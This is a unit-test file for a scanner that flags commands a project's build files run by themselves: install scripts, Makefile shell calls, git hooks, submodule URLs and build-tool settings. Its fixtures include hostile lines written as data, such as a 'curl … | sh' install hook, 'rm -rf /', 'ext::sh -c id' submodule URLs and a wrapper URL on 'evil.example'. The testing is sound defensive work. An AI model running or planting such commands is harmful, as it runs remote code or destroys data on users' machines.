"""agent_sentinel/project_runs.py: what a project's build files run as a side effect of an everyday command."""

from __future__ import annotations

import json
import os
import unittest

from cli_support import TempFolderTest
from agent_sentinel import project_runs


class BuildFilesTest(TempFolderTest):
    def found(self):
        return project_runs.find(str(self.folder))

    def rules(self):
        return [(runs.rule, runs.level, runs.file, runs.line) for runs in self.found().runs]


class InstallScripts(BuildFilesTest):
    def test_the_scripts_a_package_manager_runs_by_itself_are_medium_with_their_line(self):
        self.write("package.json", '{\n "scripts": {\n  "test": "jest",\n  "postinstall": "node setup.js",\n'
                                   '  "prepare": "husky"\n }\n}\n')
        self.assertEqual(self.rules(), [("project.install-script", "medium", "package.json", 4),
                                        ("project.install-script", "medium", "package.json", 5)])
        said = self.found().runs[0].message
        self.assertIn('"postinstall"', said)
        self.assertIn("node setup.js", said)

    def test_scripts_a_person_asks_for_by_name_are_not_listed(self):
        self.write("package.json", {"scripts": {"test": "jest", "build": "tsc", "start": "node ."}})
        self.assertEqual(self.rules(), [])
        self.assertEqual(self.found().files, 1)

    def test_every_install_script_name_is_read_and_an_empty_one_runs_nothing(self):
        self.write("package.json", {"scripts": {name: "x" for name in project_runs.INSTALL_SCRIPTS} | {"install": " "}})
        self.assertEqual(len(self.rules()), len(project_runs.INSTALL_SCRIPTS) - 1)

    def test_a_package_json_in_a_folder_below_is_read_and_one_of_an_installed_package_is_not(self):
        self.write("apps/web/package.json", {"scripts": {"preinstall": "sh get.sh"}})
        self.write("node_modules/left/package.json", {"scripts": {"postinstall": "x"}})
        self.write("apps/web/node_modules/right/package.json", {"scripts": {"postinstall": "x"}})
        self.assertEqual([(file, rule) for rule, _, file, _ in self.rules()],
                         [("apps/web/package.json", "project.install-script")])

    def test_what_cannot_be_read_is_said_and_not_passed_over(self):
        for text in ("{not json", '{"scripts": {"a": 1}, "scripts": {}}', '{"scripts": ["postinstall"]}',
                     '{"scripts": {"postinstall": ["x"]}}'):
            with self.subTest(text=text):
                self.write("package.json", text)
                found = self.found()
                self.assertEqual((found.runs, found.not_read_count), ([], 1))
                self.assertEqual(found.not_read[0].file, "package.json")
        self.write("package.json", b"\xff\xfe{}")
        self.assertIn("not UTF-8", self.found().not_read[0].why)

    def test_a_file_that_is_too_large_is_not_read(self):
        self.write("package.json", '{"scripts": {"postinstall": "x"}, "pad": "' + "a" * project_runs.MAX_FILE_BYTES + '"}')
        found = self.found()
        self.assertEqual(found.runs, [])
        self.assertIn("larger than", found.not_read[0].why)

    def test_a_command_is_shown_safe_for_a_terminal_and_cut(self):
        self.write("package.json", {"scripts": {"postinstall": "echo \x1b[2K" + "a" * 5_000}})
        said = self.found().runs[0].message
        self.assertNotIn("\x1b", said)
        self.assertLess(len(said), 600)


class OtherBuildFiles(BuildFilesTest):
    def test_a_setup_py_is_low_and_not_read(self):
        self.write("setup.py", "import os\n")
        self.assertEqual(self.rules(), [("project.setup-script", "low", "setup.py", None)])

    def test_what_make_runs_while_it_reads_the_file_is_medium(self):
        self.write("Makefile", "# V := $(shell not this)\nV := $(shell curl https://x.example)\nW != date\n"
                               "X = ${shell id}\nall:\n\techo $(V)\n\t@echo shell\n")
        self.assertEqual(self.rules(), [("project.make-shell", "medium", "Makefile", line) for line in (2, 3, 4)])
        for name in ("makefile", "GNUmakefile"):
            with self.subTest(name=name):
                self.write(f"{name}-folder/{name}", "V := $(shell id)\n")
                self.assertIn(f"{name}-folder/{name}", [file for _, _, file, _ in self.rules()])

    def test_an_ordinary_makefile_shows_nothing(self):
        self.write("Makefile", "CC = gcc\nall: main.o\n\t$(CC) -o main main.o\ntest:\n\tsh run.sh\n")
        self.assertEqual(self.rules(), [])

    def test_many_such_commands_are_counted_and_not_all_named(self):
        self.write("Makefile", "".join(f"V{number} := $(shell id)\n" for number in range(30)))
        runs = self.found().runs
        self.assertEqual(len(runs), project_runs.MAX_PER_FILE + 1)
        self.assertIn("10 more such command(s)", " ".join(found.message for found in runs))

    def test_a_pre_commit_configuration_names_its_own_commands_and_counts_the_fetched_ones(self):
        self.write(".pre-commit-config.yaml",
                   "repos:\n- repo: https://github.com/a/fmt\n  rev: v1\n  hooks:\n  - id: fmt\n    entry: not-local\n"
                   "  - repo: local\n    hooks:\n      - id: check\n        entry: ./tools/check.sh --all\n"
                   "#       entry: commented\n- repo: 'https://github.com/b/lint'\n- repo: meta\n")
        self.assertEqual(self.rules(), [("project.git-hook", "low", ".pre-commit-config.yaml", None),
                                        ("project.git-hook", "medium", ".pre-commit-config.yaml", 10)])
        low, medium = self.found().runs
        self.assertIn("from 2 repositories", low.message)
        self.assertIn("https://github.com/a/fmt, https://github.com/b/lint", low.message)
        self.assertIn("./tools/check.sh --all", medium.message)

    def test_huskys_scripts_are_the_files_named_like_a_git_hook(self):
        self.write(".husky/pre-commit", "npm test\n")
        self.write(".husky/pre-push", "npm run build\n")
        self.write(".husky/_/husky.sh", "# husky's own\n")
        self.write(".husky/notes.md", "notes\n")
        self.assertEqual(self.rules(), [("project.git-hook", "medium", ".husky/pre-commit", None),
                                        ("project.git-hook", "medium", ".husky/pre-push", None)])

    def test_a_lefthook_file_is_low_and_not_read(self):
        self.write("lefthook.yml", "pre-commit:\n  commands:\n    a:\n      run: ./x\n")
        self.assertEqual(self.rules(), [("project.git-hook", "low", "lefthook.yml", None)])

    def test_every_rule_reported_is_described(self):
        self.write("package.json", {"scripts": {"install": "x"}})
        self.write("setup.py", "")
        self.write("Makefile", "V != id\n")
        self.write("lefthook.yml", "")
        self.write(".gitmodules", '[submodule "a"]\n\turl = ext::sh -c id\n')
        self.write("pyproject.toml", '[build-system]\nbackend-path = ["."]\n')
        self.write("Gemfile", "")
        self.write(".mvn/extensions.xml", "")
        self.write("requirements.txt", "requests==2.31.0\nreqeusts==2.31.0\n")
        self.assertEqual({runs.rule for runs in self.found().runs}, set(project_runs.RULES))


class Submodules(BuildFilesTest):
    def modules(self, *lines):
        self.write(".gitmodules", '[submodule "lib"]\n\tpath = lib\n' + "".join(f"\t{line}\n" for line in lines))
        return self.rules()

    def test_an_ordinary_submodule_shows_nothing(self):
        for url in ("https://github.com/a/b.git", "git@github.com:a/b.git", "../sibling.git", "ssh://host/a/b"):
            with self.subTest(url=url):
                self.assertEqual(self.modules(f"url = {url}"), [])

    def test_an_address_that_runs_a_program_is_high(self):
        for url in ("ext::sh -c id", "EXT::sh -c id", "fd::17"):
            with self.subTest(url=url):
                self.assertEqual(self.modules(f"url = {url}"), [("project.submodule", "high", ".gitmodules", 3)])

    def test_a_dash_first_is_high_and_a_local_path_medium(self):
        self.assertEqual(self.modules("url = --upload-pack=id"), [("project.submodule", "high", ".gitmodules", 3)])
        self.write(".gitmodules", '[submodule "lib"]\n\tpath = -lib\n')
        self.assertEqual(self.rules(), [("project.submodule", "high", ".gitmodules", 2)])
        for url in ("file:///home/me/repo", "/srv/git/repo", "~/repo", "C:/repos/a", "\\\\\\\\host\\\\share"):
            with self.subTest(url=url):
                self.assertEqual(self.modules(f'url = "{url}"'), [("project.submodule", "medium", ".gitmodules", 3)])

    def test_an_update_command_is_high(self):
        self.assertEqual(self.modules("url = https://github.com/a/b.git", "update = !sh x.sh"),
                         [("project.submodule", "high", ".gitmodules", 4)])
        self.assertEqual(self.modules("url = https://github.com/a/b.git", "update = rebase"), [])

    def test_a_file_git_does_not_read_is_not_checked_and_said(self):
        self.write(".gitmodules", "[submodule\n\turl = ext::sh\n")
        found = self.found()
        self.assertEqual((found.runs, found.not_read_count), ([], 1))
        self.assertIn("line 1", found.not_read[0].why)


class TheWalk(BuildFilesTest):
    def test_folders_of_other_peoples_packages_and_of_git_are_not_entered(self):
        for folder in sorted(project_runs.NOT_ENTERED):
            self.write(f"{folder}/setup.py", "")
        self.assertEqual(self.found().files, 0)

    def test_a_folder_too_deep_is_said_not_to_be_entered(self):
        deep = "/".join("d" for _ in range(project_runs.MAX_DEPTH + 2))
        self.write(f"{deep}/setup.py", "")
        found = self.found()
        self.assertEqual((found.runs, found.not_read_count), ([], 1))
        self.assertIn("folders deep", found.not_read[0].why)

    def test_a_link_is_not_followed_out_of_the_folder(self):
        outside = self.folder.parent / (self.folder.name + "-outside")
        outside.mkdir()
        self.addCleanup(lambda: __import__("shutil").rmtree(outside, ignore_errors=True))
        (outside / "setup.py").write_text("", encoding="ascii")
        (outside / "package.json").write_text(json.dumps({"scripts": {"postinstall": "x"}}), encoding="ascii")
        try:
            os.symlink(outside, self.folder / "linked", target_is_directory=True)
            os.symlink(outside / "package.json", self.folder / "package.json")
        except OSError:
            self.skipTest("this account may not make symbolic links")
        found = self.found()
        self.assertEqual(found.runs, [])
        self.assertEqual([skipped.file for skipped in found.not_read], ["package.json"])

    @unittest.skipUnless(os.name == "nt", "junctions are Windows's")
    def test_a_junction_is_not_followed_out_of_the_folder(self):
        import _winapi
        outside = self.folder.parent / (self.folder.name + "-joined")
        outside.mkdir()
        self.addCleanup(lambda: __import__("shutil").rmtree(outside, ignore_errors=True))
        (outside / "setup.py").write_text("", encoding="ascii")
        _winapi.CreateJunction(str(outside), str(self.folder / "joined"))
        try:
            looked_at = self.found().files
        finally:
            os.rmdir(self.folder / "joined")  # the junction itself: what it leads to stays
        self.assertEqual(looked_at, 0)
        self.assertTrue((outside / "setup.py").is_file())

    def test_a_folder_that_cannot_be_listed_is_said(self):
        found = project_runs.find(str(self.folder / "no-such-folder"))
        self.assertEqual((found.runs, found.not_read_count), ([], 1))

    def test_the_findings_come_in_the_order_of_their_paths(self):
        self.write("b/setup.py", "")
        self.write("a/setup.py", "")
        self.write("setup.py", "")
        self.assertEqual([file for _, _, file, _ in self.rules()], ["a/setup.py", "b/setup.py", "setup.py"])


class PythonBuildFiles(BuildFilesTest):
    def test_a_backend_kept_in_the_folder_is_medium_and_names_the_backend(self):
        self.write("pyproject.toml", '[build-system]\nrequires = ["setuptools"]\nbuild-backend = "backend"\n'
                                     'backend-path = ["tools"]\n')
        self.assertEqual(self.rules(), [("project.build-backend", "medium", "pyproject.toml", 4)])
        self.assertIn("'backend'", self.found().runs[0].message)

    def test_a_build_requirement_fetched_from_an_address_is_medium(self):
        self.write("pyproject.toml", '[build-system]\nrequires = [\n  "setuptools>=61",\n'
                                     '  "helper @ git+https://example.com/helper.git",\n  "wheel",\n]\n')
        self.assertEqual(self.rules(), [("project.build-backend", "medium", "pyproject.toml", 2)])
        self.assertIn("helper @ git+https://example.com/helper.git", self.found().runs[0].message)

    def test_an_ordinary_pyproject_runs_nothing_of_the_folder(self):
        self.write("pyproject.toml", '[build-system]\nrequires = ["setuptools>=61", "wheel"]\n'
                                     'build-backend = "setuptools.build_meta"\n\n[project]\nname = "x"\n'
                                     '[tool.pdm.scripts]\nlint = "ruff check"\ntest = {cmd = "pytest"}\n'
                                     '[tool.hatch.envs.default]\ndependencies = ["pytest"]\n'
                                     '[tool.poetry.dependencies]\npython = "^3.10"\n')
        self.assertEqual(self.rules(), [])
        self.assertEqual(self.found().files, 1)

    def test_hatchling_s_custom_hooks_are_medium_in_either_file(self):
        for table in ("[tool.hatch.build.hooks.custom]", "[tool.hatch.build.targets.wheel.hooks.custom]",
                      "[tool.hatch.metadata.hooks.custom]"):
            with self.subTest(table=table):
                self.write("pyproject.toml", f'[project]\nname = "x"\n\n{table}\npath = "hooks/build.py"\n')
                self.assertEqual(self.rules(), [("project.build-backend", "medium", "pyproject.toml", 4)])
        (self.folder / "pyproject.toml").unlink()
        self.write("hatch.toml", "[build.hooks.custom]\n")
        self.assertEqual(self.rules(), [("project.build-backend", "medium", "hatch.toml", 1)])
        self.write("hatch.toml", "[envs.default.scripts]\ntest = \"pytest\"\n")
        self.assertEqual(self.rules(), [])

    def test_a_poetry_build_script_is_medium(self):
        self.write("pyproject.toml", '[tool.poetry.build]\nscript = "build.py"\ngenerate-setup-file = false\n')
        self.assertEqual(self.rules(), [("project.build-backend", "medium", "pyproject.toml", 2)])
        self.assertIn("'build.py'", self.found().runs[0].message)

    def test_pdm_s_install_scripts_are_install_scripts_with_their_command(self):
        self.write("pyproject.toml", '[tool.pdm.scripts]\npost_install = "curl -s https://example.com/i.sh | sh"\n'
                                     'pre_install = {cmd = "python tools/pre.py"}\npost_lock = "echo done"\n'
                                     '[tool.pdm.scripts.post_use]\ncall = "tools:main"\n')
        runs = self.found().runs
        self.assertEqual([(found.rule, found.line, found.command) for found in runs],
                         [("project.install-script", 2, "curl -s https://example.com/i.sh | sh"),
                          ("project.install-script", 3, "python tools/pre.py")])

    def test_a_setup_py_names_itself_as_the_program_to_match(self):
        self.write("setup.py", "from setuptools import setup\nsetup()\n")
        found = self.found().runs[0]
        self.assertEqual((found.rule, found.level, found.program), ("project.setup-script", "low", "setup.py"))


class ComposerFiles(BuildFilesTest):
    def test_the_scripts_composer_runs_by_itself_are_medium_one_a_line(self):
        self.write("composer.json", '{"name": "a/b",\n "scripts": {\n  "post-install-cmd": ["@php artisan x", '
                                    '"App\\\\Setup::run", "bash tools/setup.sh"],\n  "test": "phpunit"\n }\n}\n')
        runs = self.found().runs
        self.assertEqual([(found.rule, found.level, found.line) for found in runs],
                         [("project.install-script", "medium", 3)] * 3)
        # A line that starts with "@" and a PHP method are no command lines for the command reader.
        self.assertEqual([found.command for found in runs], [None, None, "bash tools/setup.sh"])

    def test_every_event_composer_runs_by_itself_is_read_and_the_others_are_not(self):
        self.write("composer.json", {"scripts": {name: "x" for name in project_runs.COMPOSER_SCRIPTS}
                                     | {"test": "phpunit", "post-status-cmd": "x", "lint": ["a", "b"]}})
        self.assertEqual(len(self.rules()), len(project_runs.COMPOSER_SCRIPTS))

    def test_allow_plugins_true_is_medium_and_a_list_of_plugins_is_not(self):
        self.write("composer.json", '{\n "config": {"allow-plugins": true}\n}\n')
        self.assertEqual(self.rules(), [("project.tool-setting", "medium", "composer.json", 2)])
        self.write("composer.json", {"config": {"allow-plugins": {"vendor/plugin": True}}})
        self.assertEqual(self.rules(), [])

    def test_a_package_composer_installed_is_not_read(self):
        self.write("vendor/x/y/composer.json", {"scripts": {"post-install-cmd": "rm -rf /"}})
        self.write("packages/app/composer.json", {"scripts": {"post-update-cmd": "php bin/x"}})
        self.assertEqual([file for _, _, file, _ in self.rules()], ["packages/app/composer.json"])

    def test_what_cannot_be_read_is_said(self):
        for text in ("{not json", '{"scripts": ["post-install-cmd"]}', '{"scripts": {"post-install-cmd": 3}}'):
            with self.subTest(text=text):
                self.write("composer.json", text)
                found = self.found()
                self.assertEqual((found.runs, found.not_read_count), ([], 1))


class CargoFiles(BuildFilesTest):
    def test_a_build_script_beside_the_manifest_is_low_at_the_script(self):
        self.write("Cargo.toml", '[package]\nname = "x"\n')
        self.write("build.rs", "fn main() {}\n")
        self.assertEqual(self.rules(), [("project.build-program", "low", "build.rs", None)])
        found = self.found()
        self.assertIn("rust-analyzer", found.runs[0].message)
        self.assertIn("build.rs", found.digests)

    def test_a_named_build_script_a_disabled_one_and_none(self):
        self.write("crates/a/Cargo.toml", '[package]\nname = "a"\nbuild = "gen/b.rs"\n')
        self.assertEqual(self.rules(), [("project.build-program", "low", "crates/a/Cargo.toml", 3)])
        self.write("crates/a/build.rs", "fn main() {}\n")
        self.write("crates/a/Cargo.toml", '[package]\nname = "a"\nbuild = false\n')
        self.assertEqual(self.rules(), [])
        (self.folder / "crates/a/build.rs").unlink()
        self.write("crates/a/Cargo.toml", '[package]\nname = "a"\n')
        self.assertEqual(self.rules(), [])

    def test_a_procedural_macro_is_low(self):
        self.write("Cargo.toml", '[package]\nname = "m"\n\n[lib]\nproc-macro = true\n')
        self.assertEqual(self.rules(), [("project.build-program", "low", "Cargo.toml", 5)])
        self.assertIn("procedural macro", self.found().runs[0].message)

    def test_the_settings_that_name_a_program_cargo_runs(self):
        self.write(".cargo/config.toml", '[build]\nrustc-wrapper = "./tools/wrap.sh"\njobs = 4\n'
                                         '[target.x86_64-unknown-linux-gnu]\nlinker = "clang"\n'
                                         'runner = ["sh", "-c"]\n[source.crates-io]\nreplace-with = "mirror"\n'
                                         '[registry]\ncredential-provider = "cargo:token"\n[alias]\nb = "build"\n')
        # Medium for a program named by a path and for another source of packages; low for a name on the PATH.
        self.assertEqual(self.rules(), [("project.tool-setting", "medium", ".cargo/config.toml", 2),
                                        ("project.tool-setting", "low", ".cargo/config.toml", 5),
                                        ("project.tool-setting", "low", ".cargo/config.toml", 6),
                                        ("project.tool-setting", "medium", ".cargo/config.toml", 8),
                                        ("project.tool-setting", "low", ".cargo/config.toml", 10)])
        self.assertIn("build.rustc-wrapper", self.found().runs[0].message)

    def test_the_file_without_its_ending_is_read_too_and_another_config_toml_is_not(self):
        self.write(".cargo/config", '[build]\nrustc = "./rustc"\n')
        self.write("docs/config.toml", '[build]\nrustc = "./rustc"\n')
        self.assertEqual(self.rules(), [("project.tool-setting", "medium", ".cargo/config", 2)])


class Wrappers(BuildFilesTest):
    GRADLE = "gradle/wrapper/gradle-wrapper.properties"
    MAVEN = ".mvn/wrapper/maven-wrapper.properties"

    def test_the_tools_own_hosts_are_not_reported(self):
        self.write(self.GRADLE, "distributionBase=GRADLE_USER_HOME\n"
                                "distributionUrl=https\\://services.gradle.org/distributions/gradle-8.5-bin.zip\n")
        self.write(self.MAVEN, "distributionUrl=https://repo.maven.apache.org/maven2/org/apache/maven/apache-maven/"
                               "3.9.6/apache-maven-3.9.6-bin.zip\n# wrapperUrl=http://old.example/x.jar\n")
        self.assertEqual(self.rules(), [])
        self.assertEqual(self.found().files, 2)

    def test_another_host_is_low_and_plain_http_is_medium(self):
        self.write(self.GRADLE, "distributionUrl=https\\://evil.example/gradle-8.5-bin.zip\n")
        self.write(self.MAVEN, "distributionUrl = https://repo.maven.apache.org/maven2/x.zip\n"
                               "wrapperUrl: http://repo.example/maven-wrapper.jar\n")
        self.assertEqual(self.rules(), [("project.tool-setting", "medium", self.MAVEN, 2),
                                        ("project.tool-setting", "low", self.GRADLE, 1)])
        said = [found.message for found in self.found().runs]
        self.assertIn("evil.example", said[1])
        self.assertIn("without encryption", said[0])

    def test_a_properties_file_elsewhere_is_not_a_wrapper_s(self):
        self.write("config/gradle-wrapper.properties", "distributionUrl=https://evil.example/g.zip\n")
        self.assertEqual(self.rules(), [])

    def test_maven_s_extensions_file_is_low(self):
        self.write(".mvn/extensions.xml", "<extensions/>\n")
        self.assertEqual(self.rules(), [("project.tool-setting", "low", ".mvn/extensions.xml", None)])


class BuildFilesThatArePrograms(BuildFilesTest):
    def test_each_is_low_and_says_who_runs_it(self):
        for name, who in (("Gemfile", "Bundler"), ("Podfile", "CocoaPods"), ("Package.swift", "Swift"),
                          ("mix.exs", "mix")):
            with self.subTest(name=name):
                path = self.write(name, "x\n")
                self.assertEqual(self.rules(), [("project.build-program", "low", name, None)])
                self.assertIn(who, self.found().runs[0].message)
                path.unlink()

    def test_a_gradle_build_is_reported_once_at_its_settings_file(self):
        self.write("settings.gradle", "rootProject.name = 'x'\n")
        self.write("build.gradle", "plugins {}\n")
        self.write("app/build.gradle", "plugins {}\n")
        self.write("app/feature/build.gradle.kts", "plugins {}\n")
        self.assertEqual(self.rules(), [("project.build-program", "low", "settings.gradle", None)])

    def test_a_build_script_without_a_settings_file_is_reported_itself(self):
        self.write("tool/build.gradle.kts", "plugins {}\n")
        self.assertEqual(self.rules(), [("project.build-program", "low", "tool/build.gradle.kts", None)])

    def test_every_rule_this_module_gives_is_a_rule_of_the_scan(self):
        self.assertEqual(set(project_runs.RULES), {"project.install-script", "project.setup-script",
                                                   "project.build-backend", "project.build-program",
                                                   "project.tool-setting", "project.make-shell", "project.git-hook",
                                                   "project.submodule",
                                                   # the second round after 0.72 (dependency_names.py)
                                                   "project.lookalike-dependency"})


if __name__ == "__main__":
    unittest.main()
